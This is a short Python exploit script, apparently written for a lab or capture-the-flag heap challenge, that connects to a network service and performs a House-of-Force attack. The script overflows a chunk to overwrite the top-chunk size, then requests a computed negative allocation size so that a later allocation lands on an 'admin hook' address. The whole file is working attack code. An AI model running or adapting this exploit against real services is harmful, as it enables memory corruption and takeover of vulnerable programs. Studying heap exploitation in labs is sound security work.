#!/usr/bin/env python3
"""Test the House-of-Force request encoded as a signed decimal."""
import re
import socket
import struct

ADMIN_HOOK = 0x6020C0
MASK64 = (1 << 64) - 1


def recvuntil(io, marker):
    data = b""
    while marker not in data:
        block = io.recv(4096)
        if not block:
            return data
        data += block
    return data


def line(io, data):
    io.sendall(data + b"\n")


with socket.create_connection(("172.31.102.101", 10172), timeout=10) as io:
    recvuntil(io, b"legacy> ")
    line(io, b"alloc 0 32")
    entry = int(re.search(rb"slot 0 = 0x([0-9a-f]+)", recvuntil(io, b"legacy> ")).group(1), 16)
    line(io, b"write 0")
    recvuntil(io, b"write.len> ")
    line(io, b"48")
    recvuntil(io, b"write.data> send 48 raw bytes:\n")
    io.sendall(b"A" * 0x28 + struct.pack("<Q", MASK64))
    recvuntil(io, b"legacy> ")

    force_unsigned = (ADMIN_HOOK - (entry + 0x20) - 0x18) & MASK64
    force_signed = force_unsigned - (1 << 64)
    line(io, b"alloc 1 " + str(force_signed).encode())
    print(recvuntil(io, b"legacy> ").decode(errors="replace"), end="")
    line(io, b"alloc 2 32")
    print(recvuntil(io, b"legacy> ").decode(errors="replace"), end="")
